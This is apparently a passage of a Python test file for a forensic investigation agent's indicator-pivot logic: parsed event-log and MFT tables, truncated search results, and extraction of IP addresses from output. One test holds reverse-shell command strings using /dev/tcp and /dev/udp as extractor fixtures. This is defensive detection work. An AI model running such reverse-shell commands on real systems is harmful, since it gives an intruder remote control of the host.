            f"[ioc pivot] account corp/jdoe is still owed on {evtx}: its rows hold jdoe in the column "
            f"targetusername, apart from its domain: search {csv_} with table.table_query "
            "where=[\"targetusername~jdoe\", \"<domain column>~corp\"]."]
        assert _query(case, ["TargetUserName~jdoe", "TargetDomainName~corp"], [], source=csv_) == [
            f"{ACCT} -> {evtx}"]
        joined = _owed(tmp_path / "joined", [ACCT], targets=(evtx,))
        rows = [{"_row": i, "PayloadData1": "Target: OTHER\\jdoe"} for i in range(3)]
        closed, notes = self._table(joined, "jdoe", rows, source=csv_)
        assert closed == [] and notes == [
            f"[ioc pivot] account corp/jdoe is still owed on {evtx}: its rows write the account whole: "
            f"search {csv_} with pattern corp[\\\\/]+jdoe."]
        assert (f"- {evtx} (1 owed): its rows write corp/jdoe whole: search {csv_} with pattern "
                "corp[\\\\/]+jdoe") in ip.format_pivot_nudge(ip.open_pivots(joined), case_dir=joined).splitlines()

    def test_a_path_at_a_drive_root_is_ruled_out_only_by_its_name(self, tmp_path):
        drive = "path:c:/evil.exe"
        rows = [{"_row": i, "FileName": "evil.exe", "ParentPath": p} for i, p in enumerate((".", ".\\Users"))]
        case = _owed(tmp_path / "split", [drive])
        closed, notes = self._table(case, r"evil\.exe", rows)
        assert closed == [] and notes == [] and ip.load_pivots(case)["layout"][TL]["path"]["split"]
        assert _query(case, [r"FileName~evil\.exe", "ParentPath~c:"], []) == []
        assert ip._settling_act(ip.load_pivots(case)["layout"], TL, drive) == ("", "")
        joined = _owed(tmp_path / "joined", [drive])
        closed, notes = self._table(joined, r"evil\.exe", [{"_row": 0, "Path": ".\\Users\\evil.exe"}])
        assert closed == [] and notes == []
        assert _grep(joined, r"c:[\\/]+evil\.exe", []) == []
        assert _grep(joined, r"evil\.exe", []) == [f"{drive} -> {TL}"]     # its name with no row


class TestATableParsedFromItsSource:
    """A search of a table a parse wrote from a source (the parse's own
    ``processed`` stamp names the table and the files it read) is a search
    of that source, though the table's name does not carry the source's
    ($MFT -> mft.csv); a filtered, overwritten or rewritten table, or the
    table of another source in the same folder, credits nothing."""
    MFT = "evidence/disk/$MFT"
    CSV = "analysis/disk/mftecmd/mft.csv"
    ROW = {"_row": 7, "EntryNumber": 1007, "FileName": "svchost.exe", "ParentPath": ".\\Windows\\Temp"}

    def _parse(self, case, output=CSV, files=(MFT,), *, cid=7, filter="", rows=None, split=0):
        (case / "analysis").mkdir(exist_ok=True)
        doc = case / "analysis" / "CASE-A_trace.json"
        entries = json.loads(doc.read_text())["entries"] if doc.exists() else []
        entries.append({"type": "tool_call", "call_id": cid, "cmd": "dotnet MFTECmd.dll",
                        "processed": {"output": output, "filter": filter,
                                      "files": [{"path": f, "rows": rows} for f in files],
                                      **({"records_split": split} if split else {})}})
        doc.write_text(json.dumps({"entries": entries}))

    def test_a_table_of_a_split_parse_credits_none_of_its_files(self, tmp_path):
        # A parse that split its records over two tables (automatic and custom
        # lists) names the first; its search cannot show the other list's records.
        auto = "evidence/CORP-WS01/Recent/AutomaticDestinations/1a2b3c4d5e6f7a8b.automaticDestinations-ms"
        cust = "evidence/CORP-WS01/Recent/CustomDestinations/9f8e7d6c5b4a3f2e.customDestinations-ms"
        table = "analysis/exports/jumplists_AutomaticDestinations.csv"
        case = _owed(tmp_path, [TEMP], targets=(auto, cust))
        self._parse(case, table, (auto, cust), split=2)
        assert _grep(case, r"svchost\.exe", [], source=table) == []
        assert {(TEMP, auto), (TEMP, cust)} <= set(_pending(case))

    def test_a_row_of_the_parsed_table_settles_its_source(self, tmp_path):
        case = _owed(tmp_path / "a", [TEMP], targets=(self.MFT,))
        assert _grep(case, r"svchost\.exe", [self.ROW], source=self.CSV) == []       # no parse recorded
        self._parse(case)
        assert _grep(case, r"svchost\.exe", [self.ROW], source=self.CSV) == [f"{TEMP} -> {self.MFT}"]
        case = _owed(tmp_path / "b", [TEMP], targets=(self.MFT,))
        self._parse(case)
        assert _grep(case, r"svchost\.exe", [], source=self.CSV) == [f"{TEMP} -> {self.MFT}"]   # no row

    OTHER = "evidence/disk/other.raw"

    @pytest.mark.parametrize("stamps, table", [
        ([{"filter": "event ids 4624"}], CSV),
        ([{"rows": 0}], CSV),
        ([{}, {"cid": 9, "files": (OTHER,)}], CSV),                     # a later parse wrote over it
        ([{}, {"cid": 8, "files": (OTHER,), "output": "analysis/disk/mftecmd/other.csv"}],
         "analysis/disk/mftecmd/other.csv")])                           # another source's table beside it
    def test_a_table_that_does_not_hold_the_source_whole_credits_nothing(self, tmp_path, stamps, table):
        case = _owed(tmp_path, [TEMP], targets=(self.MFT,))
        for stamp in stamps:
            self._parse(case, **stamp)
        assert _grep(case, r"svchost\.exe", [], source=table) == []
        assert (TEMP, self.MFT) in _pending(case)

    def test_a_table_another_call_rewrote_credits_nothing(self, tmp_path):
        case = _owed(tmp_path, [TEMP], targets=(self.MFT,))
        self._parse(case)
        (case / ".atlas" / "output_provenance.json").write_text(json.dumps(
            {"files": {self.CSV: {"call": 7, "class": "own", "rewritten_by": 12}}}))
        assert _grep(case, r"svchost\.exe", [], source=self.CSV) == []

    def test_the_raw_source_settles_through_its_table_in_two_steps(self, tmp_path):
        case = _owed(tmp_path, [TEMP], targets=(self.MFT,))
        self._parse(case)
        rows = [{"_row": i, "EntryNumber": 1000 + i, "FileName": "svchost.exe",
                 "ParentPath": f".\\Windows\\WinSxS\\amd64_{i:03d}"} for i in range(3)]
        data = {"success": True, "path": self.CSV, "pattern": "svchost.exe", "hits": rows, "hit_cap_reached": True}
        notes: list = []
        closed = ip.observe_search(case, blob="table_table_grep " + json.dumps({"path": self.CSV,
                                                                               "pattern": "svchost.exe"}),
                                   result=json.dumps(data), shown=(rows, rows), notes=notes)
        assert closed == [] and notes == [
            f"[ioc pivot] path c:/windows/temp/svchost.exe is still owed on {self.MFT}: its rows hold svchost.exe "
            f"in the column filename, apart from its folder: search {self.CSV} with table.table_query "
            "where=[\"filename~svchost.exe\", \"<folder column>~temp\"]."]
        # No row: the absence is read on the column the table's rows named.
        assert _query(case, [r"filename~svchost\.exe", "ParentPath~temp"], [], source=self.CSV) == [
            f"{TEMP} -> {self.MFT}"]


class TestATwoColumnQuery:
    def _split_table(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        assert _grep(case, r"svchost\.exe", SPLIT_ROWS, capped=True) == []
        assert ip.load_pivots(case)["layout"][TL]["path"]["split_cols"] == ["filename"]
        return case

    def test_the_name_and_the_folder_on_their_columns_settle(self, tmp_path):
        assert _query(self._split_table(tmp_path), [r"FileName~svchost\.exe", "ParentPath~temp"], []) == [
            f"{TEMP} -> {TL}"]

    @pytest.mark.parametrize("where", [
        ["FileName~temp", r"ParentPath~svchost\.exe"], [r"FileName~svchost\.exe", "FileName~temp"],
        ["FileName=svchost.exe", "ParentPath~temp"], ["ParentPath~c:/windows/temp"],
        [r"FileName~svchost\.exe", "ParentPath~temp", "Size~1"]])
    def test_any_other_query_stays_owed(self, tmp_path, where):
        assert _query(self._split_table(tmp_path), where, []) == []

    def test_a_query_on_one_table_of_a_workbook_stays_owed(self, tmp_path):
        case = self._split_table(tmp_path)
        assert _query(case, [r"FileName~svchost\.exe", "ParentPath~temp"], [], sheet="Files") == []

    def test_a_query_before_the_name_column_is_known_settles_when_it_is(self, tmp_path):
        case = _owed(tmp_path, [TEMP])
        assert _query(case, [r"FileName~svchost\.exe", "ParentPath~temp"], []) == []
        assert _grep(case, r"svchost\.exe", SPLIT_ROWS, capped=True) == [f"{TEMP} -> {TL}"]


class TestAnAccountOnALogonTable:
    """An account is searched by its user name; a domain written with a
    forward slash finds no Windows record and settles nothing."""

    @pytest.fixture
    def logons(self, tmp_path):
        import csv
        p = tmp_path / "evidence" / "security.csv"
        p.parent.mkdir(parents=True)
        with p.open("w", newline="") as f:
            w = csv.writer(f)
            w.writerow(["TimeCreated", "EventId", "SubjectAccount", "TargetDomainName", "TargetUserName"])
            for i in range(60):
                w.writerow([f"2031-01-01T10:{i:02d}:00", 4624, "CORP\\jdoe" if i % 3 == 0 else "OTHER\\svc",
                            "CORP" if i % 2 else "OTHER", "jdoe" if i % 4 else "admin"])
        return p

    def test_the_printed_term_finds_rows_and_a_slash_domain_settles_nothing(self, tmp_path, logons):
        from tools.tabular import table_grep
        rel = "evidence/security.csv"
        case = _owed(tmp_path, [ACCT], targets=(rel,))
        assert ip.pattern_term(ACCT) == "jdoe" and ip.narrowed_term(ACCT) == r"corp[\\/]+jdoe"
        assert table_grep(str(logons), ip.pattern_term(ACCT), max_hits=5)["matched_rows"] > 0
        assert table_grep(str(logons), ip.narrowed_term(ACCT), max_hits=5)["matched_rows"] > 0
        r = table_grep(str(logons), "corp/jdoe|zz9", max_hits=5)
        assert r["terms_with_no_row"] == ["corp/jdoe", "zz9"]
        assert _seen(case, "table_table_grep", {"path": rel, "pattern": "corp/jdoe|zz9"}, r) == []
        split = {"success": True, "hits": [{"_row": 7, "TargetDomainName": "CORP", "TargetUserName": "jdoe"}],
                 "hit_cap_reached": True}
        assert _seen(case, "table_table_grep", {"path": rel, "pattern": "jdoe"}, split) == [f"{ACCT} -> {rel}"]

    def test_the_user_name_with_no_row_settles(self, tmp_path):
        case = _owed(tmp_path, [ACCT])
        assert _grep(case, "jdoe|zz9", [], capped=True, terms_with_no_row=["jdoe", "zz9"]) == [f"{ACCT} -> {TL}"]


class TestACutTextResult:
    """The view off: a result longer than the limit reaches the model as its
    head and tail around the toolbox's marker, read as its head."""

    @staticmethod
    def _counted(first, terms=(), no_row=()):
        hits = [{"_row": i, "FullPath": f"C:\\Windows\\System32\\x{i}\\svchost.exe", "Time": "2031-01-01"}
                for i in range(400)]
        hits[0]["FullPath"] = first
        return {"success": True, "path": TL, "hit_cap_reached": True, "terms": list(terms),
                **({"terms_with_no_row": list(no_row)} if no_row else {}), "hits": hits}

    def _observe(self, case, data, prefix=""):
        from agent.toolbox import _truncate
        text = prefix + _truncate(json.dumps(data, indent=2), limit=12000)
        return ip.observe_search(case, blob="table_table_grep " + json.dumps(
            {"path": TL, "pattern": r"203\.0\.113\.44|svchost\.exe"}), result=text)

    def test_the_term_counts_show_no_row(self, tmp_path, monkeypatch):
        monkeypatch.setenv("ATLAS_RESULT_VIEW", "0")
        case = _owed(tmp_path, ["ip:203.0.113.44", TEMP])
        terms = [{"term": r"203\.0\.113\.44", "rows": 400}, {"term": "c:/windows/temp/svchost.exe", "rows": 900}]
        assert self._observe(case, self._counted("C:\\Windows\\System32\\svchost.exe", terms)) == []
        assert self._observe(case, self._counted("C:\\Windows\\Temp\\svchost.exe", terms),
                             prefix="[namespace auto-loaded]\n") == [f"{TEMP} -> {TL}"]

    @pytest.mark.parametrize("needle", ['"203.0.113.44"', '"evil.example.net"'])
    def test_a_cut_inside_the_term_counts_shows_nothing(self, tmp_path, needle):
        from core.shown_rows import cut_marker
        case = _owed(tmp_path, ["ip:203.0.113.44", "domain:evil.example.net"])
        data = self._counted("x", [{"term": "203.0.113.44", "rows": 400}, {"term": "evil.example.net", "rows": 3}])
        text = json.dumps(data, indent=2)
        at = text.index(needle) + len(needle)
        cut = text[:at] + cut_marker(len(text) - at - 100) + text[-100:]
        assert ip.observe_search(case, blob="table_table_grep " + json.dumps(
            {"path": TL, "pattern": "203.0.113.44|evil.example.net"}), result=cut) == []

    def test_a_cut_inside_the_absence_list_keeps_its_whole_elements(self, tmp_path):
        from core.shown_rows import cut_marker
        case = _owed(tmp_path, ["ip:10.0.0.1", "ip:203.0.113.9"])
        data = {"success": True, "hit_cap_reached": True,
                "terms_with_no_row": [r"203\.0\.113\.9", r"10\.0\.0\.15", r"10\.0\.0\.16"], "hits": [{"_row": 1}]}
        text = json.dumps(data, indent=2)
        at = text.index("10\\\\.0\\\\.0\\\\.15") + len("10\\\\.0\\\\.0\\\\.1")
        cut = text[:at] + cut_marker(len(text) - at) + text[-20:]
        closed = ip.observe_search(case, blob="table_table_grep " + json.dumps(
            {"path": TL, "pattern": r"203\.0\.113\.9|10\.0\.0\.1"}), result=cut)
        assert closed == [f"ip:203.0.113.9 -> {TL}"]


def test_the_estate_count_records_a_row_that_shows_the_full_value(tmp_path, monkeypatch):
    monkeypatch.setenv("ATLAS_ESTATE_COUNT", "1")
    case = _owed(tmp_path, [TEMP])
    src = "analysis/corp-ws05.csv"
    blob = "table_table_grep " + json.dumps({"path": src, "pattern": r"svchost\.exe"})

    def obs(hits):
        data = {"success": True, "hits": hits, "hit_cap_reached": True}
        return ip.observe_search(case, blob=blob, result=json.dumps(data), shown=(hits, hits))
    assert obs(JOINED_ROWS) == [] and obs(SPLIT_ROWS) == []
    assert obs([{"_row": 9, "Path": "C:\\Windows\\Temp\\svchost.exe"}]) == [f"{TEMP} -> {src}"]


def test_the_compact_view_credits_by_the_rows_it_showed(tmp_path):
    """Rendered as the toolbox renders it: a capped name search whose view
    shows other folders' rows credits nothing; the Temp row among the shown
    ones credits the path."""
    from core.shown_rows import shown_records
    from core.tool_result_view import render_rows_view
    case = _owed(tmp_path, [TEMP])
    args = {"path": TL, "pattern": r"svchost\.exe"}

    def run(first):
        hits = [{"_row": i, "_n": i + 1, "Time": f"2031-01-01T10:{i % 60:02d}:00",
                 "Path": f"C:\\Windows\\System32\\x{i}\\svchost.exe"} for i in range(400)]
        hits[0]["Path"] = first
        data = {"success": True, "path": TL, "pattern": args["pattern"], "matched_rows": 900,
                "returned_rows": 400, "hit_cap_reached": True, "hits": hits}
        text, note = render_rows_view(data, 12000, 5, tool="table_table_grep")
        assert 0 < note["view_rows_shown"] < 400 and 0 in note["view_row_ids"]
        shown = (shown_records(data, note["view_row_ids"]), shown_records(data))
        return ip.observe_search(case, blob="table_table_grep " + json.dumps(args), result=text, shown=shown)
    assert run("C:\\Windows\\SysWOW64\\svchost.exe") == []
    assert run("C:\\Windows\\Temp\\svchost.exe") == [f"{TEMP} -> {TL}"]


def test_a_view_that_clips_its_no_row_list_settles_by_the_payloads(tmp_path):
    """The real table.grep, rendered as the toolbox renders it under a small
    bound: the view joins terms_with_no_row into one clipped string, and the
    toolbox hands the payload's list over with the records."""
    import csv
    from agent import toolbox as TB
    from core.tool_result_view import render_rows_view
    from tools.tabular import table_grep
    src = tmp_path / "evidence" / "timeline.csv"
    src.parent.mkdir()
    with src.open("w", newline="") as fh:
        w = csv.writer(fh)
        w.writerow(["Time", "Path", "Note"])
        for i in range(900):
            w.writerow([f"2031-01-01T10:{i % 60:02d}:{i % 59:02d}", f"C:\\Windows\\System32\\x{i}\\svchost.exe",
                        "process start event"])
    iocs = [f"path:c:/programdata/vendor{i}/component/longer_name_for_tool_number_{i}.dll" for i in range(1, 30)]
    pattern = "|".join(ip.pattern_term(i) for i in [*iocs, TEMP])
    args = {"path": str(src), "pattern": pattern}
    data = table_grep(str(src), pattern)
    text, note = render_rows_view(data, 4000, 5, tool="table_table_grep")
    assert len(data["terms_with_no_row"]) == 29 and len(json.loads(text)["terms_with_no_row"]) == 1
    TB._note_shown("table_table_grep", args, data, note.get("view_row_ids"))
    shown = TB.take_shown_records()
    case = _owed(tmp_path, [*iocs, TEMP])
    assert ip.observe_search(case, blob="table_table_grep " + json.dumps(args), result=text,
                             shown=shown[:2]) == []                                  # the view's copy alone
    closed = ip.observe_search(case, blob="table_table_grep " + json.dumps(args), result=text, shown=shown)
    assert sorted(closed) == sorted(f"{i} -> {TL}" for i in iocs) and _pending(case) == {(TEMP, TL)}


class TestSpillPathSegments:
    """The spill sweep reads a quad in a local path's segment (a version
    folder) as that path's, an escaped separator run read as one separator
    at any depth, and keeps a host that opens a path or follows a network
    head, and a file named after an address."""
    V, A = "9.4.212.3", "203.0.113.45"
    DRIVE = rf"C:\Program Files\Vendor\{V}\x.exe"

    def _ips(self, tmp_path, name, text, rows=None):
        spill = tmp_path / name
        spill.write_text(text)
        return {e for e in ip._spilled_entities(str(spill), rows=rows) if e.startswith("ip:")}

    def test_the_sweep_uses_the_extractors_address_shape(self):
        from core.entities import IPV4_TOKEN
        assert ip._SPILL_TOKEN_RES[0].pattern == IPV4_TOKEN.encode()

    @pytest.mark.parametrize("encode", [
        lambda s: s + "\n",
        lambda s: json.dumps({"rows": [{"path": s}]}),
        lambda s: json.dumps([{"path": s}]),
        lambda s: json.dumps({"entries": [{"Payload": json.dumps({"Data": [{"#text": s}]})}]}),
        lambda s: "a.json:1:" + json.dumps({"path": s}) + "\n",
        lambda s: "[*] scan started\n" + s + "\n",
        lambda s: json.dumps({"stdout": "name\t" + s + "\nnext"}),
    ], ids=["plain", "json-record", "json-list", "json-in-json", "grep-prefixed-json", "bracket-banner", "tsv-in-json"])
    def test_a_version_folder_is_no_address_a_unc_host_is(self, tmp_path, encode):
        assert self._ips(tmp_path, "v", encode(self.DRIVE)) == set()
        assert self._ips(tmp_path, "u", encode(rf"\\{self.A}\C$\x.exe")) == {f"ip:{self.A}"}

    @pytest.mark.parametrize("encode", [lambda s: s + "\n", lambda s: json.dumps([{"path": s}])], ids=["plain", "json"])
    def test_a_file_named_after_an_address_is_an_address(self, tmp_path, encode):
        for path in (rf"Documents\{self.A}.rdp", rf"Recent\{self.A}.lnk", rf"C:\Users\Public\{self.A}.txt"):
            assert self._ips(tmp_path, "f", encode(path)) == {f"ip:{self.A}"}, path
        assert self._ips(tmp_path, "s", encode(rf"installed in C:\Program Files\Vendor\{self.V}.")) == set()

    @pytest.mark.parametrize("encode", [
        lambda s: json.dumps({"entries": [{"Payload": json.dumps({"p": s})}]}),
        lambda s: json.dumps({"stdout": "col\t" + s + "\tnext"}),
        lambda s: json.dumps({"stdout": "head\n" + s}),
    ], ids=["json-in-json", "tsv-in-json", "listing-in-json"])
    def test_a_field_separator_slash_before_a_json_escape_keeps_the_address(self, tmp_path, encode):
        for field in ("TERMSRV/{a}", "HIER_DIRECT/{a}", "10.0.0.1/{a}", "cifs/{a}\tnext"):
            assert f"ip:{self.A}" in self._ips(tmp_path, "f", encode(field.format(a=self.A))), field
        nested = json.dumps({"r": json.dumps({"p": f"/opt/vendor/{self.V}/x"}).replace("/", "\\/")})
        assert self._ips(tmp_path, "n", nested) == set()

    def test_a_json_escaped_slash_path_is_a_path(self, tmp_path):
        text = json.dumps({"p": f"/opt/vendor/{self.V}/bin/x"}).replace("/", "\\/")
        assert self._ips(tmp_path, "s", text) == set()

    @pytest.mark.parametrize("cmd", ["bash -i >& /dev/tcp/{a}/4444 0>&1", "cat < /dev/udp/{a}/53"])
    def test_bash_network_redirection_names_a_host(self, tmp_path, cmd):
        line = cmd.format(a=self.A)
        want = {f"ip:{self.A}"}
        assert self._ips(tmp_path, "p", line + "\n") == want
        assert self._ips(tmp_path, "j", json.dumps({"cmd": line})) == want
        assert self._ips(tmp_path, "e", json.dumps({"cmd": line}).replace("/", "\\/")) == want
        assert self._ips(tmp_path, "r", "x", rows=json.dumps({"cmd": line})) == want

    def test_mixed_rows_read_each_separator_run_in_place(self, tmp_path):
        record_first = json.dumps({"p": "a"}) + "\n" + rf"Path:\\{self.A}\share\x.exe"
        assert self._ips(tmp_path, "a", "x", rows=record_first) == {f"ip:{self.A}"}
        string_first = "listing\n" + json.dumps({"p": self.DRIVE})
        assert self._ips(tmp_path, "b", "x", rows=string_first) == set()


def test_an_ipv6_link_local_or_multicast_address_is_no_pivot_and_a_unique_local_one_is_private():
    from core.ioc_pivots import _indicator_weight, _is_pivotable
    assert not _is_pivotable("ip:fe80::a1:b2") and not _is_pivotable("ip:ff02::1")
    assert _indicator_weight("ip", "fd12:3456::7") == 1 and _indicator_weight("ip", "203.0.113.7") == 3
